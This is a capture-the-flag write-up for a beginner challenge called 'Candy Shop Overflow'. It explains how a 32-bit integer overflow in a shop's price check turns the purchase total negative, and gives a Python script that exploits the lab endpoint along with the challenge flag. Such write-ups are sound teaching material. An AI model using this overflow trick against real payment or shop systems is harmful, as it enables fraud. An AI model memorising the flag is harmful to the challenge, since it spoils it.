# Candy Shop Overflow

**Event:** L3m0n CTF 2026
**Category:** pwn
**Flag:** `L3m0n{ce9a10a23c2e29a7a001d321d177f668}`

---

A 100-point candy shop lesson. Buy enough lollipops and the "can you
afford it" check flips itself off.

```c
int total = menu[choice - 1].price * qty;      /* 32-bit multiply */
if (total > wallet) { puts("Not enough coins!"); continue; }
wallet -= total;
```

::: insight
`wallet` is a 64-bit `long long` starting at 100, but `total` is a plain
32-bit `int`. Lollipops cost 10 each, so buying `qty = 214748365` of
them computes `10 * 214748365 = 2,147,483,650` - which overflows signed
32-bit arithmetic and wraps around to `-2,147,483,646`. The guard
`total > wallet` is now comparing wallet (100) against a *negative*
number and passes trivially, and `wallet -= total` subtracts a negative
- which adds about 2.1 billion coins instead of charging anything.
:::

```python
import urllib.parse, urllib.request, http.cookiejar, re

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def post(d):
    body = urllib.parse.urlencode(d).encode()
    return op.open(urllib.request.Request(
        "https://beginner.l3m0nctf.xyz/lab/pwn/candy", data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"})).read().decode()

post({"item": "1", "qty": "214748365", "action": "buy"})     # overflow -> rich
page = post({"item": "4", "qty": "1", "action": "buy"})      # The Golden Flag Bar
print(re.findall(r"L3m0n\{[0-9a-f]{32}\}", page)[-1])
```

The shop prints its own working, which doubles as a sanity check:

```
int total = 10 * 214748365 = -2147483646   overflowed!
Bought 214748365 x Lollipop. Wallet is now 2147483746.
```

Buying item 4, the Golden Flag Bar, afterward gives:

```
L3m0n{ce9a10a23c2e29a7a001d321d177f668}
```

::: note
The lesson's own hint nudges toward keeping `qty` itself inside a valid
`int` range (`<= 2147483647`) - if the *quantity* wraps first, the
multiply lands on a different, less useful number. The negative-total
route above is the clean one. A more direct route also exists: pick a
`qty` where `(price * qty) mod 2^32` lands on a small *positive* value
no bigger than the current wallet, and buy the flag item in a single
step rather than two.
:::
